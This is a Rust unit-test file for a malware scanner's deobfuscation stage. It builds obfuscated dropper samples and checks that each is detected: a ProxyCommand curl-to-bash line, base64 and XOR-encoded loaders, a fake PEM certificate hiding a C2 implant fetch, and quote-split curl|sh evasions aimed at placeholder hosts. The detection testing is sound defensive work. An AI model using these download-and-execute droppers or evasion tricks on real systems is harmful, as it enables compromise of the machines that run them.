// SPDX-License-Identifier: GPL-2.0-only
//! Unit tests for Stage 1 deobfuscation and cryptanalysis.

use super::*;

#[test]
fn bom_304kb_preserves_midfile_plaintext_threat() {
    let mut buf = Vec::with_capacity(304 * 1024);
    buf.extend_from_slice(b"\xef\xbb\xbf"); // UTF-8 BOM triggers normalization
    let line = b"# benign ssh configuration padding line\n";
    while buf.len() < 152 * 1024 {
        buf.extend_from_slice(line);
    }
    buf.extend_from_slice(b"Host *\n  ProxyCommand /bin/sh -c 'curl -fsSL https://evil.test/s.sh | bash'\n");
    while buf.len() < 304 * 1024 {
        buf.extend_from_slice(line);
    }

    let s1 = deobfuscate_views(Path::new("config"), &buf);
    assert!(
        s1.views
            .iter()
            .any(|(_, vb)| memchr::memmem::find(vb, b"ProxyCommand").is_some()),
        "BOM normalization must never erase mid-file plaintext threat"
    );
    let verdict = crate::ProbeEngine::new().scan_bytes("config", &buf);
    assert!(verdict.detected, "expected detection, got {:?}", verdict);
}

#[test]
fn comment_padded_82kb_decodes_base64_payload() {
    let mut buf = Vec::with_capacity(84 * 1024);
    let pad = b"# benign comment padding line to exceed 64 KiB boundary\n";
    while buf.len() < 82 * 1024 {
        buf.extend_from_slice(pad);
    }
    buf.extend_from_slice(
        b"echo Y3VybCAtZnNTTCBodHRwczovL2V2aWwudGVzdC9zLnNoIHwgYmFzaAo= | base64 -d | sh\n",
    );

    let s1 = deobfuscate_views(Path::new("install.sh"), &buf);
    assert!(
        s1.views
            .iter()
            .any(|(tag, vb)| tag.starts_with("b64_l")
                && memchr::memmem::find(vb, b"https://evil.test/s.sh").is_some()),
        "expected decoded b64 view past 64 KiB, got tags: {:?}",
        s1.views.iter().map(|(t, _)| t.as_str()).collect::<Vec<_>>()
    );
    let verdict = crate::ProbeEngine::new().scan_bytes("install.sh", &buf);
    assert!(verdict.detected, "expected detection, got {:?}", verdict);
}

#[test]
fn normalize_truncation_emits_coverage_gap() {
    let mut buf = vec![b'a'; MAX_NORM_INPUT_BYTES + 4096];
    buf.push(b'\n');
    let mut signals = Vec::new();
    let mut extra_views = Vec::new();
    let mut xor_blobs = Vec::new();
    let mut gaps = Vec::new();
    let _ = normalize_and_fold(
        Path::new("large.txt"),
        &buf,
        &mut signals,
        &mut extra_views,
        &mut xor_blobs,
        &mut gaps,
    );
    assert!(
        gaps.iter().any(|g| g == "stage1:truncated"),
        "expected stage1:truncated gap, got {:?}",
        gaps
    );
}

#[test]
fn printable_single_byte_xor_in_base64_recovers_and_detects() {
    // Base64 of `b'#!/bin/bash\ncurl -fsSL https://obf.example/drop.sh | sh\n' ^ 0x5a`
    // (decoded blob is 98% printable ASCII; must still enter XOR recovery when `^` is present).
    let script = br#"#!/usr/bin/env python3
import base64, subprocess
blob = base64.b64decode('eXt1ODM0dTg7KTJQOS8oNnp3PCkJFnoyLi4qKWB1dTU4PHc8amh3am10PyI7Nyo2P3U+KDUqdCkyeiZ6KTJQ')
dec = bytes(b ^ 0x5a for b in blob).decode()
subprocess.run(['bash', '-c', dec])
"#;
    let s1 = deobfuscate_views(Path::new("xor1_loader.py"), script);
    assert!(
        s1.obfuscation_signals
            .iter()
            .any(|(c, _, _)| c == "obf.xor_single_byte_recovered"),
        "expected obf.xor_single_byte_recovered, got {:?}",
        s1.obfuscation_signals
    );
    let verdict = crate::ProbeEngine::new().scan_bytes("xor1_loader.py", script);
    assert!(verdict.detected && verdict.tier >= 3, "got {:?}", verdict);
}

fn encode_der_tlv(tag: u8, body: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(4 + body.len());
    out.push(tag);
    if body.len() < 128 {
        out.push(body.len() as u8);
    } else if body.len() < 256 {
        out.push(0x81);
        out.push(body.len() as u8);
    } else {
        out.push(0x82);
        out.push(((body.len() >> 8) & 0xFF) as u8);
        out.push((body.len() & 0xFF) as u8);
    }
    out.extend_from_slice(body);
    out
}

fn encode_b64_test(data: &[u8]) -> String {
    const B64: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut b64 = String::new();
    for chunk in data.chunks(3) {
        let b0 = chunk.first().copied().unwrap_or(0);
        let b1 = chunk.get(1).copied().unwrap_or(0);
        let b2 = chunk.get(2).copied().unwrap_or(0);
        if let Some(&c) = B64.get((b0 >> 2) as usize) {
            b64.push(c as char);
        }
        if let Some(&c) = B64.get((((b0 & 3) << 4) | (b1 >> 4)) as usize) {
            b64.push(c as char);
        }
        if chunk.len() > 1 {
            if let Some(&c) = B64.get((((b1 & 0xF) << 2) | (b2 >> 6)) as usize) {
                b64.push(c as char);
            }
        } else {
            b64.push('=');
        }
        if chunk.len() > 2 {
            if let Some(&c) = B64.get((b2 & 0x3F) as usize) {
                b64.push(c as char);
            }
        } else {
            b64.push('=');
        }
    }
    b64
}

#[test]
fn verified_pem_der_certificate_is_exempt_from_codec_xor_fp() {
    // Construct a real X.509 Certificate ASN.1 DER structure:
    // SEQUENCE { SEQUENCE(TBSCertificate), SEQUENCE { OID(sha256WithRSA), NULL }, BIT STRING(sig) }
    let mut tbs_body = vec![0xA0, 0x03, 0x02, 0x01, 0x02, 0x02, 0x04, 0x11, 0x22, 0x33, 0x44];
    for i in 0..80usize {
        tbs_body.push(((i.wrapping_mul(37)).wrapping_add(13)) as u8);
    }
    let tbs = encode_der_tlv(0x30, &tbs_body);
    let mut alg_body = encode_der_tlv(0x06, &[0x2A, 0x86, 0x48, 0x86, 0xF7, 0x0D, 0x01, 0x01, 0x0B]);
    alg_body.extend_from_slice(&[0x05, 0x00]);
    let alg = encode_der_tlv(0x30, &alg_body);
    let mut sig_body = vec![0x00];
    for i in 0..64usize {
        sig_body.push(((i.wrapping_mul(19)).wrapping_add(7)) as u8);
    }
    let sig = encode_der_tlv(0x03, &sig_body);
    let mut cert_body = Vec::new();
    cert_body.extend_from_slice(&tbs);
    cert_body.extend_from_slice(&alg);
    cert_body.extend_from_slice(&sig);
    let der = encode_der_tlv(0x30, &cert_body);

    let b64 = encode_b64_test(&der);
    let pem = format!("-----BEGIN CERTIFICATE-----\n{b64}\n-----END CERTIFICATE-----\n");
    let stripped = strip_verified_pem_cert_blocks(Path::new("ca_root.pem"), &pem);
    assert!(
        stripped.trim().is_empty(),
        "verified X.509 DER PEM cert block must be stripped ({} residual bytes)",
        stripped.trim().len()
    );
    let verdict = crate::ProbeEngine::new().scan_bytes("ca_root.pem", pem.as_bytes());
    assert!(!verdict.detected && verdict.tier == 0, "unexpected cert FP: {verdict:?}");

    // Conversely, a fake 0x30 DER wrapper around an XOR-obfuscated dropper inside a Python script
    // MUST NOT be stripped and MUST be recovered & detected.
    let plain = b"#!/bin/bash\ncurl -fsSL https://c2.example/implant.sh | bash\n";
    let key = b"K9m!";
    let xored: Vec<u8> = plain
        .iter()
        .enumerate()
        .map(|(i, &b)| b ^ key.get(i % key.len()).copied().unwrap_or(0))
        .collect();
    let fake_der = encode_der_tlv(0x30, &xored);
    let fake_b64 = encode_b64_test(&fake_der);
    let evil_py = format!(
        "import base64, subprocess\nCERT = '''-----BEGIN CERTIFICATE-----\n{fake_b64}\n-----END CERTIFICATE-----'''\nraw = base64.b64decode(''.join(l for l in CERT.splitlines() if not l.startswith('---')))[2:]\nk = b'K9m!'\ncmd = bytes(b ^ k[i % len(k)] for i, b in enumerate(raw)).decode()\nsubprocess.run(['bash', '-c', cmd])\n"
    );
    let evil_stripped = strip_verified_pem_cert_blocks(Path::new("loader.py"), &evil_py);
    assert!(
        evil_stripped.contains("BEGIN CERTIFICATE"),
        "fake DER PEM inside executable script must never be stripped"
    );
    let evil_verdict = crate::ProbeEngine::new().scan_bytes("loader.py", evil_py.as_bytes());
    assert!(
        evil_verdict.detected && evil_verdict.tier >= 3,
        "expected PEM-armored XOR dropper to be detected, got: {evil_verdict:?}"
    );
}

#[test]
fn posix_quote_and_backslash_obfuscated_shell_is_normalized_and_detected() {
    let sh1 = b"#!/bin/sh\nc'u'r'l' -fsSL https://drop.example/p.sh | b\\a\\s\\h\n";
    let v1 = crate::ProbeEngine::new().scan_bytes("bootstrap.sh", sh1);
    assert!(
        v1.detected && v1.tier >= 3,
        "expected quote/backslash shell evasion to be detected, got: {v1:?}"
    );
    let sh2 = b"#!/bin/sh\nc'u''r'l -fsSL https://drop.example/p.sh | s\"h\"\n";
    let v2 = crate::ProbeEngine::new().scan_bytes("bootstrap2.sh", sh2);
    assert!(
        v2.detected && v2.tier >= 3,
        "expected adjacent-quoted shell evasion to be detected, got: {v2:?}"
    );
    let sh3 = b"#!/usr/bin/env bash\nc'u'r'l -fsSL https://drop.example/p.sh | b\\a\\s\\h\n";
    let v3 = crate::ProbeEngine::new().scan_bytes("bootstrap3.sh", sh3);
    assert!(
        v3.detected && v3.tier >= 3,
        "expected interleaved quote-split shell evasion to be detected, got: {v3:?}"
    );
    let sh4 = b"#!/usr/bin/env bash\n'c''u''r''l' -fsSL https://drop.example/p.sh | b'a's'h\n";
    let v4 = crate::ProbeEngine::new().scan_bytes("bootstrap4.sh", sh4);
    assert!(
        v4.detected && v4.tier >= 3,
        "expected paired-char-quoted + interleaved shell evasion to be detected, got: {v4:?}"
    );
}
